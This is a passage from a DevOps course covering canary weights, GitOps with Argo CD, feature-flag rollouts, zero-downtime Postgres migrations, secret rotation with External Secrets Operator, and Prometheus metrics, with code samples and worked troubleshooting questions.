4. **Fix**: let something in the request path do the split: a Gateway API route with weights, a service mesh, or a cloud load balancer. The weight then no longer depends on the number of Pods.
5. **Also note**: a weight on *requests* means one user can meet both versions within a minute. If this is a problem (different UI, different data format), split by a header or cookie, or use a feature flag ([topic 34](#34-feature-flags)).

```javascript
// Argo Rollouts without a router: canary = ceil(replicas * weight), the rest stays stable
const share = (replicas, weightPct) => {
  const canary = Math.ceil((replicas * weightPct) / 100);
  return `${canary} canary + ${replicas - canary} stable: ${Math.round((canary / replicas) * 100)}%`;
};
console.log(share(10, 5));    // 1 canary + 9 stable: 10%
console.log(share(3, 5));     // 1 canary + 2 stable: 33%
console.log(share(100, 1));   // 1 canary + 99 stable: 1%
```

> **Interactive animation:** `q-32-canary-share`

<a id="33-gitops"></a>

## 33. GitOps & Pull-Based Delivery

### Theory

- **Push CD** `CI runs kubectl apply with cluster admin creds` <!-- ok -->
- **Pull GitOps** `Argo CD / Flux inside cluster reconciles Git` <!-- great -->
- **Rollback** `git revert` <!-- great -->

In traditional push-based CD, your CI runner (GitHub Actions) holds credentials for the production cluster, often far too powerful ones, and runs `kubectl apply` at the end of a workflow. If someone later runs `kubectl edit` manually, CI has no idea production drifted until the next deploy.

**GitOps** flips the direction: an agent running *inside* the cluster (**Argo CD** or **Flux**) continuously watches a Git repository containing your Kubernetes manifests (`overlays/prod/`). To deploy v1.4.3, CI opens (or commits) a 1-line image digest bump in the GitOps repo. Argo CD detects the commit (it asks Git every two to three minutes, or at once with a webhook), applies the diff, and can undo manual changes. Every production change has a Git author, PR review, and audit trail — and rolling back is literally `git revert`.

> **Diagram:** `push-vs-pull` — Push CD hands CI the keys; GitOps lets the cluster pull from Git. Push: CI with admin keys → `kubectl apply` → cluster, manual edits go unnoticed. Pull: CI commits the digest → Git ← Argo CD pulls → applies, and reverts manual edits.

> **Analogy** 📡
>
> **Picture it — subscribing to a published menu vs letting delivery drivers into the kitchen**
>
> Push CD hands external CI runners keys to your production kitchen. GitOps locks the kitchen door and has the head chef (Argo CD) check the official Git menu board every few minutes, updating the kitchen to match whatever was approved on the board.

> **Interactive animation:** `gitops` — rendered by the page script in the HTML version.

```yaml
# Argo CD Application manifest — reconciles overlays/prod automatically
apiVersion: argoproj.io/v1alpha1
kind: Application
metadata:
  name: orders-prod
  namespace: argocd
spec:
  project: default
  source:
    repoURL: https://github.com/acme/deploy-manifests.git
    targetRevision: main
    path: apps/orders/overlays/prod
  destination:
    server: https://kubernetes.default.svc
    namespace: prod
  syncPolicy:
    automated:
      prune: true       # Delete resources removed from Git
      selfHeal: true    # Revert manual kubectl edits automatically
```

```bash
# Check sync and health status in Argo CD
argocd app get orders-prod --refresh | grep -E "Sync Status|Health Status"
# Sync Status:        Synced to main (8a4c2d1)
# Health Status:      Healthy
```

#### When to Use It & How to Approach Problems with It

1. **CI holds admin keys to production?** Let an agent in the cluster pull from Git instead.
2. **Need a manual fix with `selfHeal` on?** Change Git. A hand edit is reverted.
3. **A value flaps between two numbers?** Give each field one owner. With an HPA, remove `replicas` from Git.
4. **Before you enable `prune`:** know that deleting a folder in Git can delete what runs in the cluster.

- **Strength — strong security boundary and instant auditability** CI never needs production cluster-admin credentials; every change to prod is a reviewed Git commit.
- **Weakness — `prune: true` requires care** Deleting a directory in Git with `prune: true` immediately deletes those live Kubernetes resources in the cluster — protect `main` with branch protection and required reviews.

> **Warning**
>
> **Separate your application source repo (or CI branch) from your rendered deployment manifests (or use a dedicated `deploy/` path) so CI updating an image tag does not trigger an infinite CI build loop.**

#### Order inside a sync, and many applications

1. **Sync waves** put resources in order. The annotation `argocd.argoproj.io/sync-wave: "-1"` runs before wave `0` (the default). Argo CD waits until everything in one wave is healthy before it starts the next.
2. **Hooks** run a Job at a fixed point: `argocd.argoproj.io/hook: PreSync` is the usual place for the "expand" database migration ([topic 35](#35-zero-downtime-migrations)). If the Job fails, the new version is not deployed.
3. **ApplicationSet** creates one Application per environment, cluster, or folder from a template. This replaces copying Application files.
4. **Promotion is a Git change**: staging and production are folders. "Promote" means a pull request that copies the digest from `overlays/staging` to `overlays/prod`. Tools like Kargo automate exactly this step.
5. **Secrets do not go into this repository in readable form.** Commit an `ExternalSecret` ([topic 36](#36-secrets-config)), or an encrypted file (SOPS, Sealed Secrets).

### Questions

1. You scale by hand on an Argo CD cluster with `selfHeal`. What then?

What happens when an engineer runs `kubectl scale deployment/orders-api --replicas=10` during an incident on a cluster managed by Argo CD with `selfHeal: true`?

#### 1. Change Git, Not the Cluster **Reverted within seconds**

Within seconds, Argo CD detects that live cluster state (`replicas: 10`) differs from Git (`replicas: 6`) and **automatically reverts it back to 6**! During an incident, either commit the scale-up to Git (takes 30 seconds and stays permanent/audited) or explicitly pause auto-sync in Argo CD while mitigating, then commit the fix to Git.

```javascript
const git = { image: "orders@sha256:aaa", replicas: 6 };
const live = { image: "orders@sha256:aaa", replicas: 10 };

const drift = (desired, actual, ignore = []) =>
  Object.keys(desired).filter((k) => !ignore.includes(k) && desired[k] !== actual[k])
    .map((k) => `${k}: ${actual[k]} -> ${desired[k]}`);

console.log(drift(git, live));                 // [ 'replicas: 10 -> 6' ]
console.log(drift(git, live, ["replicas"]));   // []      what "ignoreDifferences" does for an HPA
```

```python
git_desired = {"image": "orders@sha256:aaa", "replicas": 6}
cluster_live = {"image": "orders@sha256:aaa", "replicas": 10}

drift = {k: (cluster_live[k], git_desired[k]) for k in git_desired if cluster_live[k] != git_desired[k]}
print("Detected drift (live -> desired):", drift)
# Detected drift (live -> desired): {'replicas': (10, 6)}
```

2. Pod count flaps between 3 and 9 with Argo CD and an HPA. Fix it

You add an HPA to a service that Argo CD manages with `selfHeal: true`. The manifest in Git still says `replicas: 3`. During the next traffic peak the number of Pods jumps between 3 and 9 every few seconds, and errors rise. Explain it and fix it.

#### 1. Give Each Field One Owner **Remove `replicas` from Git**

1. **Two controllers own one field.** The HPA sets `replicas: 9` because CPU is high. Argo CD sees a difference to Git, where it says 3, and sets it back within seconds. The HPA reacts again, and so on.
2. **Each of them works correctly.** The mistake is the configuration: a field in the desired state must have exactly one owner.
3. **Fix**: delete the `replicas` line from the manifest in Git. Then Argo CD has no opinion about it, and the HPA is the only owner.
4. **If the line comes from a chart you cannot change**: tell Argo CD to ignore the field with `ignoreDifferences`, together with the sync option `RespectIgnoreDifferences=true`, so that it is also ignored when a sync is applied.
5. **The same pattern appears elsewhere**: a VPA that changes requests, a service mesh that injects a sidecar, a certificate manager that fills in a CA bundle.

```yaml
# In the Argo CD Application, under spec:
spec:
  ignoreDifferences:
    - group: apps
      kind: Deployment
      jsonPointers:
        - /spec/replicas
  syncPolicy:
    syncOptions:
      - RespectIgnoreDifferences=true
```

> **Interactive animation:** `q-33-hpa-flap`

<a id="34-feature-flags"></a>

## 34. Deploy Is Not Release: Feature Flags & Progressive Delivery

### Theory

- **Deploy** `shipping code to prod (engineering)` <!-- great -->
- **Release** `turning feature on for users (product)` <!-- great -->
- **Kill switch** `disable in < 1s without redeploy` <!-- great -->

**Deploying** means pushing code onto production servers. **Releasing** means exposing a new behaviour to customers. Coupling those two events forces teams to hold unfinished code on long-lived branches and makes every product launch a high-stress deploy.

A **feature flag** decouples them: you merge dark code behind `if flags.enabled("new-checkout", user):` every day on `main`, test it in production with internal staff (`@acme.com`), roll it out to `1% → 10% → 50% → 100%` of users, and flip the kill switch off in under a second if anything misbehaves — with zero redeployment.

> **Diagram:** `flag-buckets` — At 25% the flag is on for buckets 0 to 24. `user_103` is in bucket 19 → new checkout; `user_101` (34), `user_104` (44) and `user_102` (86) → old checkout. Raising to 50% adds `user_101` and `user_104`.

> **Analogy** 💡
>
> **Picture it — wiring a room before flipping the breaker**
>
> Electricians install outlets and light fixtures weeks before a building opens (deploy). On opening day, the manager walks over and flips the dimmer switch from 0% to 100% (release).

> **Interactive animation:** `feature-flag` — rendered by the page script in the HTML version.

**Code — a sticky percentage rollout**

```javascript
import { createHash } from "node:crypto";

// The same user always lands in the same bucket 0..99, on every Pod and in every language
const bucket = (flag, userId) =>
  parseInt(createHash("sha256").update(`${flag}:${userId}`).digest("hex").slice(0, 8), 16) % 100;
const isEnabled = (flag, userId, rolloutPct) => bucket(flag, userId) < rolloutPct;

for (const id of ["user_101", "user_102", "user_103", "user_104"]) {
  console.log(id, "-> enabled at 25%:", isEnabled("new-checkout", id, 25));
}
// user_101 -> enabled at 25%: false
// user_102 -> enabled at 25%: false
// user_103 -> enabled at 25%: true
// user_104 -> enabled at 25%: false
```

```python
import hashlib

def is_enabled(flag_name, user_id, rollout_pct):
    # Deterministic hash so the same user always sees the same experience
    bucket = int(hashlib.sha256(f"{flag_name}:{user_id}".encode()).hexdigest()[:8], 16) % 100
    return bucket < rollout_pct

for uid in ("user_101", "user_102", "user_103", "user_104"):
    print(uid, "-> enabled at 25%:", is_enabled("new-checkout", uid, 25))
# user_101 -> enabled at 25%: False
# user_102 -> enabled at 25%: False
# user_103 -> enabled at 25%: True
# user_104 -> enabled at 25%: False
```

#### When to Use It & How to Approach Problems with It

1. **Half-built feature, small daily merges?** Put it behind a flag and release it later.
2. **Rolling out to a percentage?** Hash the flag name with the user ID so each user keeps the same answer.
3. **Need a kill switch?** Check how fast the SDK gets changes. Polling can take a full interval.
4. **When you add a release flag:** give it an owner and a date to delete it.

- **Strength — trunk-based development without half-baked UX** Engineers merge small daily PRs safely, and product managers control launch timing independently.
- **Weakness — flag debt rots the codebase** Leaving 80 permanent `if flag:` branches in code creates an untestable combinatorial explosion. Give every release flag an **owner and an expiration date** (e.g., delete within 2 weeks of reaching 100%).

> **Warning**
>
> **Never evaluate a feature flag via a synchronous remote HTTP call on every request.** Use an SDK that caches rules in memory and streams updates asynchronously — if the flag service goes down, your app must fall back cleanly to safe defaults (`False`).

#### Four kinds of flags, four lifetimes

Not every flag is temporary. Write the kind down when you create the flag, because it decides who may change it and when it must go:

1. **Release flag** — hides unfinished work. Lives days to weeks. Changed by the team. Delete it two weeks after it reached 100%.
2. **Experiment flag** — A/B test. Lives until the result is significant. Changed by product people. The bucket must stay fixed during the test.
3. **Operations flag (kill switch)** — turns off an expensive or fragile feature. Lives for years, on purpose. Test it regularly, otherwise it will not work on the day you need it.
4. **Permission flag** — "customer X has the premium export". This is business data and lives forever. It belongs in your product database with a real access model, not in the flag tool.

To avoid being tied to one vendor, use the **OpenFeature** SDK in your code. It is a common API for flags (a CNCF project), and the vendor is a plug-in behind it.

### Questions

1. Why must percentage rollouts hash the flag name and user ID?

Why must percentage rollouts hash `(flag_name + user_id)` rather than calling `random.random() < 0.10`?

#### 1. Deterministic Hash Bucketing **Sticky per user**

Calling `random.random()` flips the feature on and off on every page reload for the same user, creating a broken, flickering UX and invalidating A/B metrics. Hashing `flag_name + user_id` makes bucket assignment **sticky** (consistent across reloads and Pods) while ensuring different flags don't always hit the exact same 10% of users.

```python
import hashlib

def bucket(flag, uid):
    return int(hashlib.sha256(f"{flag}:{uid}".encode()).hexdigest()[:8], 16) % 100

users = [f"u{i}" for i in range(100)]
at_10 = {u for u in users if bucket("search-v2", u) < 10}
at_50 = {u for u in users if bucket("search-v2", u) < 50}
print("10% subset of 50%:", at_10.issubset(at_50), "| counts:", len(at_10), len(at_50))
# 10% subset of 50%: True | counts: 9 44
```

2. A kill switch takes a full minute to act. Why, and is that fine?

At 14:00:00 an operator turns the kill switch off for a broken feature. Errors do not stop immediately: they fall in steps and end at 14:01:00. Each step is a group of Pods. The flag tool promises "changes in milliseconds". Where does the minute come from, and is it acceptable?

#### 1. Check How the SDK Updates **60-second polling**

1. **The SDK in each Pod keeps the rules in memory.** Evaluation must be local, because a network call per request would be slow and would make the flag service a single point of failure.
2. **This SDK polls** every 60 seconds. Each Pod started at another moment, so each has its own rhythm: a new group of Pods learns the change every few seconds, and the slowest one after a full minute.
3. **Streaming** is what the vendor means by milliseconds: the SDK holds an open connection and gets a push. Often a proxy or firewall closes that connection, and the SDK silently falls back to polling. Check the SDK's log.
4. **Is it acceptable?** For a release flag, yes. For a kill switch that protects payments, no: use streaming, poll every few seconds as fallback, and export the *age of the rules* as a metric, so you can see Pods with old rules.
5. **Do not forget caches**: if the feature's output is cached in a CDN or in Redis, the old result lives on until it expires, whatever the flag says.

```javascript
const POLL = 60;
const podStartOffsets = [2, 11, 19, 33, 47, 58];           // second in each minute when a Pod polls
const learnedAfter = podStartOffsets.map((s) => s % POLL).sort((a, b) => a - b);

const stillBroken = (t) => learnedAfter.filter((s) => s > t).length / learnedAfter.length;
for (const t of [0, 15, 30, 45, 60]) console.log(`${t}s: ${Math.round(stillBroken(t) * 100)}% of Pods still use the old value`);
// 0s: 100% of Pods still use the old value
// 15s: 67% of Pods still use the old value
// 30s: 50% of Pods still use the old value
// 45s: 33% of Pods still use the old value
// 60s: 0% of Pods still use the old value
```

> **Interactive animation:** `q-34-kill-switch`

<a id="35-zero-downtime-migrations"></a>

## 35. Zero-Downtime Database Migrations

### Theory

- **Pattern** `Expand → Migrate → Contract` <!-- great -->
- **Never do in one step** `RENAME / DROP column` <!-- bad -->
- **Lock safety** `CREATE INDEX CONCURRENTLY` <!-- great -->

During a rolling update, **old code (v1) and new code (v2) talk to the exact same database at the same time**. If you rename or drop a column in a single migration (`ALTER TABLE users RENAME COLUMN name TO full_name`), every running v1 Pod immediately crashes with `column "name" does not exist` — and rolling back to v1 fails too!

The **Expand-and-Contract** pattern splits the change into small steps. Every step works together with the code before it *and* after it, so you can stop or go back at any point:

1. **Expand**: Add the new nullable column `full_name`. Nobody uses it yet.
2. **Write both, read old**: Deploy code that writes `name` *and* `full_name`, but still **reads `name`**. Wait until no old Pod is running.
3. **Backfill**: A throttled background job copies `name` → `full_name` for the old rows, in small batches (1,000 rows at a time). One giant `UPDATE` would hold locks on all rows until it ends and fill the disk with old row versions. Then check that both columns are equal, and make `full_name` `NOT NULL` with `NOT VALID` first and `VALIDATE CONSTRAINT` second.
4. **Read new**: Deploy code that reads `full_name` and still writes both. If something is wrong, roll back: `name` is up to date.
5. **Contract**: Remove the `NOT NULL` from `name`, deploy code that uses only `full_name`, and drop `name` when you are sure that you will not roll back any more.

> **Diagram:** `expand-contract` — Five steps, and at every step both running versions work. Rows: 1 expand, 2 write both / read old, 3 backfill, 4 read new, 5 contract. Columns: `name`, `full_name`, old Pods, new Pods.

A tempting shortcut is to read `COALESCE(full_name, name)` already in step 2. Do not do it: old Pods still update only `name`, and then the new Pods show the outdated `full_name`. The second question below shows this bug.

> **Analogy** 🌉
>
> **Picture it — replacing a highway bridge without closing traffic**
>
> You never blow up the old bridge before building the new one. You build the new span alongside it (Expand), shift traffic gradually onto the new span (Migrate/Backfill), and demolish the old bridge only after zero cars use it (Contract).

> **Interactive animation:** `db-migration` — rendered by the page script in the HTML version.

```bash
# Postgres: dangerous vs safe index creation on a 50M-row table
# BAD: acquires SHARE lock and blocks all INSERT/UPDATE/DELETE for minutes
# CREATE INDEX idx_orders_user_id ON orders (user_id);

# GOOD: builds index online without blocking writes (must run outside transaction)
psql "$DATABASE_URL" -c "CREATE INDEX CONCURRENTLY idx_orders_user_id ON orders (user_id);"
# CREATE INDEX

# If it is interrupted, a broken index with this name stays behind. "IF NOT EXISTS" would then
# say "already exists, skipping" and report success. Always look for invalid indexes:
psql "$DATABASE_URL" -c "SELECT indexrelid::regclass AS index FROM pg_index WHERE NOT indisvalid;"
#        index
# --------------------
#  idx_orders_user_id          -> DROP INDEX CONCURRENTLY idx_orders_user_id; and build it again
```

```python
# Step 2: write both columns, so old and new code always see the same value
def save_user_expand(row, new_name):
    row["name"] = new_name        # old code reads this
    row["full_name"] = new_name   # the new column is filled along the way
    return row

user = save_user_expand({"id": 7}, "Ada Lovelace")
print(user)   # {'id': 7, 'name': 'Ada Lovelace', 'full_name': 'Ada Lovelace'}
```

#### When to Use It & How to Approach Problems with It

1. **Renaming or dropping a column?** Use expand, migrate, contract. Each step must work with the code before and after it.
2. **Before any `ALTER TABLE`:** set a lock timeout. A waiting change can make queries queue behind it.
3. **Filling old rows?** Copy in small batches, not in one giant `UPDATE`.
4. **Before code stops writing an old column:** drop its `NOT NULL`. Why both versions run at once is in [topic 10](#10-pods-deployments).

- **Strength — zero downtime and safe rollback at every step** Until step 5, the old column always holds the current value, so rolling the code back is always safe.
- **Weakness — several PRs instead of one** Splitting a column rename into three or four deploys feels slow — until the first time a single-step rename breaks every running Pod during peak checkout. If the only reason is a nicer name, consider renaming it in the code only.

> **Warning**
>
> **In Postgres, always set `SET lock_timeout = '2s';` at the top of every migration.** Even a fast `ALTER TABLE ADD COLUMN` needs an `ACCESS EXCLUSIVE` lock (nobody else may touch the table) for a millisecond; if a long-running analytics query is holding a read lock, your migration queues behind it — and *blocks every subsequent app query* behind your migration until it fails or completes!

### Questions

1. Why can adding a column still cause an outage in Postgres?

Why can `ALTER TABLE orders ADD COLUMN discount INT NOT NULL DEFAULT 0` lock a table in older databases, and why is `SET lock_timeout = '2s'` still essential in current Postgres versions?

#### 1. Bound the Lock Wait **Queued queries pile up**

Modern Postgres (11+) adds a column with a constant `DEFAULT` in O(1) metadata time without rewriting the table — *however*, `ALTER TABLE` still must acquire an `ACCESS EXCLUSIVE` lock briefly. If an open transaction is running a slow `SELECT` on `orders`, the `ALTER TABLE` waits in the lock queue, and every new `SELECT`/`INSERT` from your web servers queues *behind* the `ALTER TABLE`, causing a full site outage. Setting `lock_timeout = '2s'` makes the migration abort safely and retry instead of queueing production traffic.

```javascript
// Walk along the primary key: no OFFSET, and safe to stop and start again
const rows = Array.from({ length: 2500 }, (_, i) => ({ id: i + 1, name: `user ${i + 1}`, full_name: null }));

const backfillBatch = (afterId, size) => {
  // UPDATE users SET full_name = name
  //  WHERE id IN (SELECT id FROM users WHERE id > $1 AND full_name IS NULL ORDER BY id LIMIT $2)
  // RETURNING id;
  const batch = rows.filter((r) => r.id > afterId && r.full_name === null).slice(0, size);
  batch.forEach((r) => (r.full_name = r.name));
  return batch.at(-1)?.id ?? null;
};

let last = 0;
for (let next; (next = backfillBatch(last, 1000)) !== null; last = next) {
  console.log(`rows ${last + 1}..${next}`);     // in production: short pause here, watch replication lag
}
// rows 1..1000
// rows 1001..2000
// rows 2001..2500
console.log("left:", rows.filter((r) => r.full_name === null).length);   // left: 0
```

```python
total_rows = 2500
batch_size = 1000
batches = 0
for offset in range(0, total_rows, batch_size):
    end = min(offset + batch_size, total_rows)
    batches += 1
    print(f"Batch {batches}: backfilled rows {offset + 1}..{end}")
# Batch 1: backfilled rows 1..1000
# Batch 2: backfilled rows 1001..2000
# Batch 3: backfilled rows 2001..2500
```

2. After a column rename, old names come back. Find the sequence

During a rename from `name` to `full_name`, version 2 writes both columns and reads `COALESCE(full_name, name)`. The rollout takes 20 minutes. Afterwards some users complain: "I changed my name and the old one came back." No error in any log. Find the sequence of events.

#### 1. Trace Mixed-Version Writes **Old Pods skip new column**

1. **Minute 3**: Ada saves "Ada Lovelace". A *new* Pod handles it and writes both columns.
2. **Minute 9**: Ada changes it to "Ada King". This time an *old* Pod handles it. Old code does not know the new column, so it updates only `name`.
3. **Minute 10**: A new Pod shows the profile. `full_name` is not empty, so `COALESCE` returns the outdated "Ada Lovelace".
4. **Later the damage becomes permanent**: the backfill skips the row because `full_name` is already filled, and finally `name` with the correct value is dropped.
5. **Fix**: while old Pods run, `name` is the only truth. Read `name` in this phase. Before you switch the reads, run a repair: `UPDATE … SET full_name = name WHERE full_name IS DISTINCT FROM name`.
6. **Alternative**: a database trigger that copies `name` to `full_name` on every write. Then it does not matter which version writes.

```bash
psql <<'SQL'
CREATE TABLE users (id bigserial PRIMARY KEY, name text NOT NULL, full_name text);
INSERT INTO users (name) VALUES ('Ada'), ('Grace');
UPDATE users SET name = 'Ada Lovelace', full_name = 'Ada Lovelace' WHERE id = 1;   -- new Pod
UPDATE users SET name = 'Ada King' WHERE id = 1;                                   -- old Pod
SELECT id, name, full_name, COALESCE(full_name, name) AS shown FROM users ORDER BY id;
SQL
#  id |   name   |  full_name   |    shown
# ----+----------+--------------+--------------
#   1 | Ada King | Ada Lovelace | Ada Lovelace      <- wrong
#   2 | Grace    |              | Grace
```

> **Interactive animation:** `q-35-rename-lost`

3. Sign-ups fail after code stops writing a column. What was skipped?

Step 5 of the same migration: you deploy code that writes only `full_name`. Every sign-up now fails with `null value in column "name" of relation "users" violates not-null constraint`. Which step was forgotten, and what is the general check that finds such mistakes before production?

#### 1. Drop the Constraint First **Old column still required**

1. **The old column still has its rule.** `name` is `NOT NULL` and has no default. The new code does not fill it any more, so every `INSERT` fails. `UPDATE` statements still work, which is why a quick manual test looked fine.
2. **Forgotten step**: `ALTER TABLE users ALTER COLUMN name DROP NOT NULL;` *before* the deploy that stops writing it. It is quick and safe.
3. **Right now**: run this statement. It repairs the sign-up immediately, faster than a rollback.
4. **General check**: in CI, run the tests of the *previous* release against the *new* schema, and the tests of the new release against the *old* schema. Both must pass, because both combinations exist in every rolling update.

```bash
# 1. Make sure no row is missing the new value, then forbid empty values (two short locks instead of a long one)
psql -c "ALTER TABLE users ADD CONSTRAINT users_full_name_nn NOT NULL full_name NOT VALID;"   # Postgres 18+
psql -c "ALTER TABLE users VALIDATE CONSTRAINT users_full_name_nn;"
# before 18: ADD CONSTRAINT … CHECK (full_name IS NOT NULL) NOT VALID, VALIDATE, then SET NOT NULL

# 2. The old column becomes optional
psql -c "ALTER TABLE users ALTER COLUMN name DROP NOT NULL;"

# 3. Deploy the code that uses only full_name. Days later:
psql -c "SET lock_timeout = '2s'; ALTER TABLE users DROP COLUMN name;"
```

<a id="unit-8"></a>

## Unit 8 — Observability, Reliability & Security

Managing production secrets and zero-downtime key rotation, instrumenting services with Prometheus and OpenTelemetry, setting SLOs and error budgets that prevent alert fatigue, running calm incidents and blameless postmortems, and securing the software supply chain.

<a id="36-secrets-config"></a>

## 36. Production Configuration, Secrets & Rotation

### Theory

- **Rule** `never commit secrets to Git` <!-- bad -->
- **Sync** `External Secrets Operator / Vault` <!-- great -->
- **Rotation** `dual-active keys → swap → revoke` <!-- great -->

In [topic 12](#12-k8s-config-networking) you saw that Kubernetes `Secret` YAML is only base64-encoded. In production, secrets live in a dedicated secret manager (**AWS Secrets Manager**, **GCP Secret Manager**, **HashiCorp Vault**) and are synced into the cluster at runtime by **External Secrets Operator (ESO)** or mounted as an in-memory `tmpfs` volume via the **Secrets Store CSI Driver** — so Git only ever holds a *reference* (`remoteRef.key: prod/orders/database`), never the secret itself.

The hardest part of secrets is **zero-downtime rotation**. If you overwrite an API key or database password in place, every running Pod immediately starts failing authentication until restarted. Always rotate in three phases:

1. **Issue**: Create `key_v2` alongside active `key_v1` (both valid simultaneously).
2. **Switch**: Update the secret store to `key_v2` and roll the Deployment so all Pods use `key_v2`.
3. **Revoke**: Verify zero traffic uses `key_v1`, then revoke `key_v1`.

> **Diagram:** `key-rotation-phases` — Rotate in three phases so a working key always exists. Issue: `key_v1` and `key_v2` both valid → switch: Pods roll to `key_v2` → revoke: `key_v1` revoked once unused.

> **Analogy** 🔑
>
> **Picture it — re-keying an office with a two-lock door**
>
> You install the new lock (`key_v2`) while the old lock (`key_v1`) still opens the door. Once every employee has their new key, you remove the old cylinder — nobody ever gets locked out in the hallway.

> **Interactive animation:** `secrets-flow` — rendered by the page script in the HTML version.

```yaml
# ExternalSecret — safe to commit to Git; syncs real value from AWS Secrets Manager
apiVersion: external-secrets.io/v1      # v1beta1 is no longer served by current versions
kind: ExternalSecret
metadata:
  name: orders-db-creds
  namespace: prod
spec:
  refreshInterval: 1h
  secretStoreRef:
    name: aws-secrets-manager
    kind: ClusterSecretStore
  target:
    name: orders-db-secret
  data:
    - secretKey: DATABASE_URL
      remoteRef:
        key: prod/orders/database
        property: url
```

```bash
# Scan your Git repo for accidentally committed keys before pushing
gitleaks git --no-banner .        # the whole history; "gitleaks git --staged" in a pre-commit hook
# INF no leaks found
```

#### When to Use It & How to Approach Problems with It

1. **A secret reached Git?** Revoke and rotate at once. Deleting the commit is not enough.
2. **Rotating a key or password?** Issue the new one, switch all Pods, then revoke the old one.
3. **Errors during a password rotation?** The old credential was removed while Pods still used it.
4. **Where should secrets live?** In a secret manager, with Git holding only a reference.

- **Strength — auditable access and painless rotation** Secret managers log every read, enforce IAM least privilege, and support automatic database credential rotation.
- **Weakness — leaked secrets in Git history stay forever** Deleting a secret in a follow-up commit does *not* remove it from Git history. The moment a key hits a remote repo, treat it as compromised and **rotate it immediately**.

> **Warning**
>
> **Never pass secrets as CLI arguments (`--password=xyz`) or bake them into `Dockerfile` `ENV`/`ARG`.** CLI arguments are visible to every process via `ps aux` and `/proc/<pid>/cmdline`.

#### Database passwords: two users, not two passwords

An API key can exist twice. A database user normally has *one* password, and changing it locks out every Pod that still has the old one. The common solution is two users with the same rights:

1. **Create `orders_a` and `orders_b`**, both members of the role `orders_app` that owns the permissions.
2. **The application uses `orders_a`** today. `orders_b` is idle.
3. **To rotate**: set a new password for `orders_b`, put user *and* password of `orders_b` into the secret store, roll the Pods.
4. **When no session of `orders_a` is left** (`SELECT count(*) FROM pg_stat_activity WHERE usename = 'orders_a'`), change its password too. Next time the roles are swapped.
5. **Better still, no password at all**: AWS RDS, Google Cloud SQL and Azure can check a short-lived token of the Pod's own identity. There is nothing left to rotate or to leak.

### Questions

1. A secret key was force-pushed away in 30 seconds. Is it safe?

A developer accidentally pushed a Stripe production secret key to a private GitHub repo, noticed 30 seconds later, and ran `git commit --amend && git push --force`. Is the key safe?

#### 1. Revoke and Rotate at Once **Treat as compromised**

No. Treat any secret that ever touched a remote Git server as permanently compromised: CI webhooks, GitHub's reflog/dangling commits, forks, or developer pulls may already have cached it. Immediately **revoke and rotate** the Stripe key first, then add pre-commit secret scanning (`gitleaks` / GitHub Push Protection) so it cannot happen again.

```javascript
import { createHash, timingSafeEqual } from "node:crypto";

// The server stores only hashes, accepts old and new key for a while, and counts who uses which
const hash = (key) => createHash("sha256").update(key).digest();
const active = [
  { id: "v1", hash: hash("demo-old-key"), uses: 0 },
  { id: "v2", hash: hash("demo-new-key"), uses: 0 },
];

const authenticate = (key) => {
  const presented = hash(key);
  const match = active.find((k) => timingSafeEqual(k.hash, presented));
  if (match) match.uses++;
  return match?.id ?? null;
};

console.log(authenticate("demo-old-key"), authenticate("demo-new-key"), authenticate("wrong"));   // v1 v2 null
const safeToRevoke = (id) => active.find((k) => k.id === id).uses === 0;    // look at the last 24 hours in reality
console.log("revoke v1 now?", safeToRevoke("v1"));                          // revoke v1 now? false
```

```python
valid_keys = {"key_v1_old", "key_v2_new"}

def authenticate(token):
    return token in valid_keys

print("Old pod auth:", authenticate("key_v1_old"))   # Old pod auth: True
print("New pod auth:", authenticate("key_v2_new"))   # New pod auth: True
```

2. A database password rotation causes errors. When, and why?

The security team rotates the database password in AWS Secrets Manager at 10:00 and deletes the old one. External Secrets Operator is installed with `refreshInterval: 1h`; the Pods read the password from an environment variable. When do errors start, when do they end, and what is wrong with the procedure?

#### 1. Overlap Old and New Credentials **Old one deleted too early**

1. **10:00**: the old password is invalid. Open connections keep working, because the database checks a password only when a connection is opened. So the first errors appear a little later, when the pool opens a new connection. That delay makes the cause hard to see.
2. **Until 11:00**: ESO copies the new value into the Kubernetes Secret at its next refresh, up to an hour later.
3. **After that still errors**: the Pods have the old value in their environment and never read it again. They recover only when they are replaced. Pods that crash and restart get the new value, so the picture is mixed.
4. **What is wrong**: old and new were never valid at the same time. The correct order is issue → switch → *check that nobody uses the old one* → revoke.
5. **Make the switch automatic**: a tool such as Stakater Reloader restarts a Deployment when its Secret changes, or mount the Secret as a file and let the pool read it for each new connection.

```bash
# Copy the new value now instead of waiting for the next refresh
kubectl annotate externalsecret orders-db-creds -n prod force-sync="$(date +%s)" --overwrite
kubectl rollout restart deployment/orders-api -n prod
kubectl rollout status deployment/orders-api -n prod

# Only when this list no longer shows the old user may it be disabled
psql "$ADMIN_URL" -c "SELECT usename, count(*) FROM pg_stat_activity GROUP BY usename;"
```

> **Interactive animation:** `q-36-rotation`

<a id="37-logs-metrics"></a>

## 37. Observability I: Structured Logging & RED/USE Metrics

### Theory

- **Services** `RED (Rate, Errors, Duration)` <!-- great -->
- **Resources** `USE (Utilization, Saturation, Errors)` <!-- good -->
- **Trap** `high-cardinality metric labels` <!-- bad -->

In [topic 15](#15-observability-basics) you wrote structured JSON logs and tracked basic RED metrics. **RED** describes a *service*: Rate, Errors, Duration. **USE** describes a *resource* such as a CPU, a disk, or a connection pool: **U**tilization (how busy, for example 18 of 20 connections in use), **S**aturation (how much work is waiting, for example 7 requests in the queue for a connection), and **E**rrors. Users feel RED; USE tells you why. At production scale, two details separate useful Prometheus metrics from broken ones:

1. **Histograms over Averages**: Never alert on *average* latency. If 99 requests take 10 ms and 1 takes 5,000 ms, the average is a deceptive 60 ms while 1% of your users are timing out. Export a **Histogram** (`http_request_duration_seconds_bucket`) so Prometheus can estimate **p95** and **p99** across all Pods (`histogram_quantile(0.99, ...)`). It is an estimate, because a classic histogram knows only how many requests fell into each bucket. Prometheus also has *native histograms* (no longer experimental since the 3.x releases) with many automatic buckets: more exact, cheaper, and no bucket limits to choose.
2. **Cardinality discipline**: Every unique combination of metric label values creates a separate time series in Prometheus memory. Labels like `method="GET"`, `route="/orders/:id"`, and `status="200"` are bounded (tens of series). Putting raw `user_id` or unnormalized URLs (`/orders/847291`) in a metric label creates *millions* of time series and crashes your metrics server! Put high-cardinality IDs in **logs and traces**, never in metric labels.

> **Analogy** 📊
>
> **Picture it — a restaurant kitchen's ticket rail vs a daily ledger**
>
> Metrics are the ledger tallying orders by dish type (`pasta`, `salad`, `steak` — 10 rows). Putting each customer's phone number as a separate ledger column explodes the book into 100,000 pages; phone numbers belong on individual receipts (logs/traces).

